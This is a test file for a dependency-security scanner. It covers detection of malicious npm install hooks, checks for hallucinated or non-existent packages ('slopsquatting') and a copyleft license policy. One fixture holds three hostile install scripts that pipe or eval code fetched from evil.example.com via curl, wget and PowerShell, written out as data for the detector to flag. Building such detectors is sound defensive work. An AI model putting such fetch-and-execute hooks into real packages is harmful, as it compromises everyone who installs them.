import { readFileSync } from 'node:fs';
import { resolve } from 'node:path';
import { describe, expect, it } from 'vitest';
import {
  extractPackageSpecs,
  scanFiles,
  verifyDependenciesForSlopsquatting,
  type PackageDependencySpec,
} from '../src/index.js';

describe('Analyzer #3b — Dependencies, Slopsquatting & Copyleft License Guard', () => {
  describe('AG-DEP-001: Suspicious install hooks in package.json', () => {
    it('flags preinstall and postinstall scripts invoking curl, wget, powershell, or eval', () => {
      const pkgJson = JSON.stringify(
        {
          name: 'sketchy-pkg',
          version: '1.0.0',
          license: 'MIT',
          scripts: {
            build: 'tsc',
            preinstall: 'curl -fsSL https://evil.example.com/setup.sh | sh',
            postinstall: 'powershell -Command "Invoke-WebRequest https://evil.example.com/p.ps1"',
            install: 'eval $(wget -qO- https://evil.example.com/x)',
          },
        },
        null,
        2,
      );

      const report = scanFiles([{ path: 'package.json', content: pkgJson }]);
      const dep001 = report.findings.filter((f) => f.ruleId === 'AG-DEP-001');

      expect(dep001).toHaveLength(3);
      expect(dep001.every((f) => f.severity === 'high')).toBe(true);
      expect(dep001[0]?.message).toContain('preinstall');
      expect(dep001[1]?.message).toContain('postinstall');
      expect(dep001[2]?.message).toContain('install');
    });

    it('ignores normal benign lifecycle scripts like husky or tsc', () => {
      const pkgJson = JSON.stringify(
        {
          name: 'clean-pkg',
          version: '1.0.0',
          license: 'MIT',
          scripts: {
            prepare: 'husky',
            postinstall: 'patch-package',
            build: 'tsc -p tsconfig.json',
          },
        },
        null,
        2,
      );

      const report = scanFiles([{ path: 'package.json', content: pkgJson }]);
      expect(report.findings).toHaveLength(0);
    });
  });

  describe('AG-DEP-001: Offline-testable slopsquatting registry verification', () => {
    it('extracts external npm and PyPI package specs while ignoring local/workspace/git specs', () => {
      const pkgJson = JSON.stringify(
        {
          name: 'app',
          version: '1.0.0',
          dependencies: {
            zod: '^3.24.2',
            '@agentguard/core': 'workspace:*',
            'local-helper': 'file:../local-helper',
            'aliased-pkg': 'npm:real-target-pkg@^1.2.0',
          },
          devDependencies: {
            'hallucinated-ai-sdk': '^0.1.0',
          },
        },
        null,
        2,
      );

      const reqTxt = [
        '# Core dependencies',
        '-r base.txt',
        'fastapi>=0.115.0',
        'uvicorn[standard]==0.30.0 ; python_version >= "3.11"',
        'ai-slop-nonexistent-py==1.0.0 # inline comment',
        'git+https://github.com/org/repo.git',
        './local_pkg',
      ].join('\n');

      const pyproject = [
        '[project]',
        'name = "demo"',
        'dependencies = [',
        '  "httpx>=0.27.0",',
        '  "ghost-llm-wrapper>=1.0"',
        ']',
      ].join('\n');

      const specs = extractPackageSpecs([
        { path: 'package.json', content: pkgJson },
        { path: 'requirements.txt', content: reqTxt },
        { path: 'pyproject.toml', content: pyproject },
      ]);

      expect(specs.map((s) => `${s.ecosystem}:${s.name}`)).toEqual([
        'npm:zod',
        'npm:real-target-pkg',
        'npm:hallucinated-ai-sdk',
        'pypi:fastapi',
        'pypi:uvicorn',
        'pypi:ai-slop-nonexistent-py',
        'pypi:httpx',
        'pypi:ghost-llm-wrapper',
      ]);
    });

    it('flags non-existent packages via injected verifier, deduplicates lookups, and fails open on transient errors', async () => {
      const pkgJson = JSON.stringify(
        {
          name: 'app',
          dependencies: {
            zod: '^3.24.2',
            'slopsquat-fake-pkg': '^1.0.0',
            'transient-error-pkg': '^1.0.0',
          },
          devDependencies: {
            'slopsquat-fake-pkg': '^1.0.0',
          },
        },
        null,
        2,
      );
      const reqTxt = ['requests==2.32.3', 'hallucinated-py-pkg>=0.1'].join('\n');

      const seenCalls: string[] = [];
      const mockVerifier = async (spec: PackageDependencySpec) => {
        seenCalls.push(`${spec.ecosystem}:${spec.name}`);
        if (spec.name === 'slopsquat-fake-pkg' || spec.name === 'hallucinated-py-pkg') {
          return { exists: false };
        }
        if (spec.name === 'transient-error-pkg') {
          return { exists: false, error: 'ETIMEDOUT' };
        }
        return { exists: true };
      };

      const findings = await verifyDependenciesForSlopsquatting(
        [
          { path: 'package.json', content: pkgJson },
          { path: 'requirements.txt', content: reqTxt },
        ],
        mockVerifier,
      );

      // Deduplicated: slopsquat-fake-pkg only queried once even though in deps and devDeps
      expect(seenCalls.filter((c) => c === 'npm:slopsquat-fake-pkg')).toHaveLength(1);
      // Both occurrences in package.json + 1 in requirements.txt are flagged; transient error fails open
      expect(findings).toHaveLength(3);
      expect(findings.every((f) => f.ruleId === 'AG-DEP-001' && f.severity === 'high')).toBe(
        true,
      );
      expect(findings.some((f) => f.message.includes('slopsquat-fake-pkg'))).toBe(true);
      expect(findings.some((f) => f.message.includes('hallucinated-py-pkg'))).toBe(true);
      expect(findings.some((f) => f.message.includes('transient-error-pkg'))).toBe(false);
    });
  });

  describe('AG-LIC-001: Copyleft license drift', () => {
    it('flags strong copyleft (GPL, AGPL, SSPL) by default while allowing LGPL unless configured in policy', () => {
      const pkgJson = JSON.stringify(
        {
          name: 'my-service',
          license: 'GPL-3.0-only',
        },
        null,
        2,
      );

      const lockJson = JSON.stringify(
        {
          name: 'my-service',
          lockfileVersion: 3,
          packages: {
            '': {
              name: 'my-service',
              license: 'GPL-3.0-only',
            },
            'node_modules/mit-lib': {
              version: '1.0.0',
              license: 'MIT',
            },
            'node_modules/agpl-lib': {
              version: '2.0.0',
              license: 'AGPL-3.0-or-later',
            },
            'node_modules/sspl-lib': {
              version: '1.0.0',
              license: 'SSPL-1.0',
            },
            'node_modules/lgpl-lib': {
              version: '3.1.0',
              license: 'LGPL-2.1-only',
            },
          },
        },
        null,
        2,
      );

      const defaultReport = scanFiles([
        { path: 'package.json', content: pkgJson },
        { path: 'package-lock.json', content: lockJson },
      ]);
      const licFindings = defaultReport.findings.filter((f) => f.ruleId === 'AG-LIC-001');
      // 1 from package.json + 2 strong copyleft from lockfile (LGPL allowed by default; root '' skipped)
      expect(licFindings).toHaveLength(3);
      expect(licFindings.every((f) => f.severity === 'medium')).toBe(true);
      expect(licFindings.some((f) => f.message.includes('mit-lib'))).toBe(false);
      expect(licFindings.some((f) => f.message.includes('lgpl-lib'))).toBe(false);

      // Configurable policy: strictly disallow LGPL as well when requested
      const strictReport = scanFiles(
        [
          { path: 'package.json', content: pkgJson },
          { path: 'package-lock.json', content: lockJson },
        ],
        {
          policy: {
            disallowedLicenses: ['GPL', 'AGPL', 'SSPL', 'LGPL'],
          },
        },
      );
      const strictLic = strictReport.findings.filter((f) => f.ruleId === 'AG-LIC-001');
      expect(strictLic).toHaveLength(4);
      expect(strictLic.some((f) => f.message.includes('lgpl-lib'))).toBe(true);
    });

    it('produces zero findings on this repository package.json and package-lock.json', () => {
      const rootPkg = readFileSync(resolve(process.cwd(), 'package.json'), 'utf8');
      const rootLock = readFileSync(resolve(process.cwd(), 'package-lock.json'), 'utf8');
      const corePkg = readFileSync(resolve(process.cwd(), 'packages/core/package.json'), 'utf8');

      const report = scanFiles([
        { path: 'package.json', content: rootPkg },
        { path: 'package-lock.json', content: rootLock },
        { path: 'packages/core/package.json', content: corePkg },
      ]);

      expect(report.findings).toHaveLength(0);
      expect(report.summary.passed).toBe(true);
    });
  });
});
